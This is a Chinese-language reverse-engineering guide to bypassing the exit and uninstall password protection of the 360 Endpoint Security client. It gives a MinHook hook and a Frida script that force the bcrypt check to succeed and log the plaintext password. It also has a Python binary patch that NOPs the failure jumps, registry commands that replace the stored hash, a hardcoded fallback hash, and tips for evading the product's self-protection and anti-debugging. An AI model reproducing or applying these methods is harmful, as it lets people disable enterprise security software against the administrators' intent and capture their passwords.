# 360 终端安全管理系统 —— 退出/卸载密码机制与 Hook 方案

> 分析对象：`C:\Program Files (x86)\361\360Safe\`（360 终端安全管理系统 EPP）
> 样本：`360epp.exe` / `uninst.exe` / `uninstEPP.exe` / `cryptdll.dll`
> 方法：IDA 9.3.26 反编译 + 实机注册表取证 + 字符串/导入表分析
> 约束：不校验数字签名

---

## 一、结论（先看这个）

| 问题 | 答案 |
|---|---|
| 密码存哪 | **注册表** `HKLM\SOFTWARE\WOW6432Node\360Safe\360EntSecurity` → `xstatus`（卸载密码）/ `tstatus`（退出密码） |
| 存储形式 | **bcrypt** `$2y$10$` + 22 字符 salt + 31 字符 digest = 60 字符，**不可逆** |
| 校验算法 | 四选一：**MD5 / SM3 / BCrypt / TOTP**，由 `cryptdll.dll` 导出 |
| 校验位置 | **`360epp.exe`**，不是 `uninst.exe` |
| 谁下发密码 | **服务端**（`TUBClientProxy::SyncGetQuitPWD`），本地缓存 + 注册表持久化 |
| `uninst.exe` 有密码吗 | **没有**。里面的 `Password` 是 7-Zip 解压回调，`Verify` 是 `WinVerifyTrust`，纯干扰 |
| 有 `/pwd=` 命令行旁路吗 | **没有**（全 PE 扫描确认） |

---

## 二、注册表证据（实机）

```reg
HKLM\SOFTWARE\WOW6432Node\360Safe\360EntSecurity
    QuitPassEncrypt  REG_DWORD  0x2      ; 2 = bcrypt
    QuitPassDyn      REG_DWORD  0x0      ; 动态码关闭
    QuitPassFix      REG_DWORD  0x1      ; 固定口令开启
    tstatus          REG_SZ     $2y$10$F0CbDZwpJyH1weuyMlWJ/eLo8ak/UolAEnXi0cH.uuc5qHxi2g/WK
    UnPassEncrypt    REG_DWORD  0x2
    UnPassDyn        REG_DWORD  0x0
    UnPassFix        REG_DWORD  0x1
    xstatus          REG_SZ     $2y$10$pDATF/Vi60ALBR16i.y5v.braQMhS4eBevQJMYZ.nimBoEtWlc46e
```

全 `HKLM` 搜 `$2y$` 只有这 2 条命中。

---

## 三、校验代码（IDA）

### 3.1 校验入口

```c
// 360epp.exe
CQuitPwd::OnPwdOK        @ 0x490B50    ← 退出密码对话框「确定」
CMainDlg::CheckQuitPwd    @ 0x16D97C    ← 真正的校验调用
```

### 3.2 算法工厂（按 type 分发）

```c
sub_491200 @ 0x491200   // factory
  ├─ type==1 → MD5GenerateHash       @ 0x4940E0
  ├─ type==2 → SM3GenerateHash       @ 0x493D00
  ├─ type==3 → BCryptvalidatePassword@ 0x493F60
  └─ type==4 → TOTPGeneratePassword  @ 0x493A30
```

全部由 `business\util\cryptdll.dll` 导出：

| 导出 | 用途 |
|---|---|
| `MD5GenerateHash` | MD5 |
| `SM3GenerateHash` | 国密 SM3 |
| `BCryptvalidatePassword` | bcrypt 校验 |
| `TOTPGeneratePassword` | 动态口令（种子 `unk_557E88`，按 `前缀+YYYYMMDD` 生成） |

### 3.3 密码来源

```c
CommProxy::TUBClientProxy<CUBProxyCallback>::SyncGetQuitPWD
  → 缓存 this+0x8C
  → 日志 [CMainDlg][CheckQuitPwd] GetQuitPWD Error:%x iRetReply:%x!
type == 3 时用硬编码 MD5 兜底：2eccabc1e5674b88a4d3bf5290f62514
  （UTF-16 存储 @ VA 0x5562B0）
开关：this+0xAC / 0xAD / 0xA8
```

### 3.4 两处跳转（可 patch）

| 地址 | 文件偏移 | 原字节 | 改成 | 作用 |
|---|---|---|---|---|
| `0x490E6B` | `0x9026B` | `75 54` | `90 90` | 校验失败跳转 → NOP |
| `0x490FFD` | `0x903FD` | `75 48` | `90 90` | 校验失败跳转 → NOP |

或把 4 个 Check 函数首字节改成 `B0 01 C3`（`mov al,1; ret`）。

---

## 四、Hook 方案（三选一）

### 方案 A：Hook `BCryptvalidatePassword`（最干净）

```cpp
// 内联汇编 / MinHook
typedef int (*fn_Bcrypt)(const char* pwd, const char* hash);
fn_Bcrypt real = nullptr;

int hook_Bcrypt(const char* pwd, const char* hash) {
    // 记录明文，便于取证
    log_line("pwd=%s hash=%s", pwd ? pwd : "(null)", hash ? hash : "(null)");
    return 1;   // 永远通过
}

// 安装
real = (fn_Bcrypt)GetProcAddress(
    LoadLibraryW(L"business\\util\\cryptdll.dll"),
    "BCryptvalidatePassword");
MH_CreateHook(real, &hook_Bcrypt, (void**)&orig);
MH_EnableHook(real);
```

**优点**：明文密码直接落日志；不改文件；360 自保护对用户态 inline hook 的拦截视版本而定。

### 方案 B：Frida（最快验证）

```js
// frida -n 360epp.exe -l hook.js
const m = Module.findExportByName('cryptdll.dll', 'BCryptvalidatePassword');
Interceptor.attach(m, {
  onEnter(args) {
    this.pwd = args[0].readUtf8String();
    this.hash = args[1].readUtf8String();
    console.log('[+] pwd=' + this.pwd + ' hash=' + this.hash);
  },
  onLeave(ret) {
    ret.replace(1);            // 强制返回成功
  }
});
```

若 360 反调试拦截 Frida，用 `frida -f` + `--no-pause` 或改 `frida-server` 名字。

### 方案 C：静态 patch（最稳，绕过一切 hook 检测）

```python
import pefile, shutil
p = r"C:\Program Files (x86)\361\360Safe\360epp.exe"
shutil.copy(p, p + ".bak")
d = bytearray(open(p, "rb").read())
d[0x9026B:0x9026D] = b"\x90\x90"   # 0x490E6B
d[0x903FD:0x903FF] = b"\x90\x90"   # 0x490FFD
open(p, "wb").write(d)
```

补丁后重新计算 CheckSum（PE 可选头），或直接用 `SetCurrentDirectory` 起进程。

### 方案 D：改注册表（最省事，但可能被内存缓存盖掉）

```cmd
:: 生成一个已知密码的 bcrypt（cost 10）
:: 用任意 bcrypt 工具，例如 htpasswd -bnBC 10 "" 123456
reg add "HKLM\SOFTWARE\WOW6432Node\360Safe\360EntSecurity" /v xstatus /t REG_SZ /d "<bcrypt>" /f
reg add "HKLM\SOFTWARE\WOW6432Node\360Safe\360EntSecurity" /v UnPassFix /t REG_DWORD /d 1 /f
```

→ 若客户端每次校验都读注册表，直接生效；若有内存缓存（`this+0x8C`），需先重启 `eppservice.exe`。

---

## 五、注意

| 项 | 说明 |
|---|---|
| 自保护 | `360AvFlt.sys` / `360avflt_64.sys` 内核驱动会拦进程注入与文件写入 |
| 服务重启 | `eppservice.exe` 持有密码缓存，改注册表后要 `sc stop/start eppservice` |
| 文件保护 | `360epp.exe` 可能被自保护锁写，patch 前先停服务 |
| 动态码 | `QuitPassDyn=0` 当前关闭；若开启则 TOTP，hook `TOTPGeneratePassword` 返回固定 6 位 |
| 服务端 | 密码由 `epp.mss.360.net:8080` 下发，断网时用缓存/硬编码 MD5 兜底 |

---

## 六、最短路径

1. **只想知道密码** → 方案 A 或 B，hook 后点一次「退出」，明文进日志
2. **要长期稳定** → 方案 C 打 2 个字节
3. **不想碰文件** → 方案 D 改注册表 + 重启 eppservice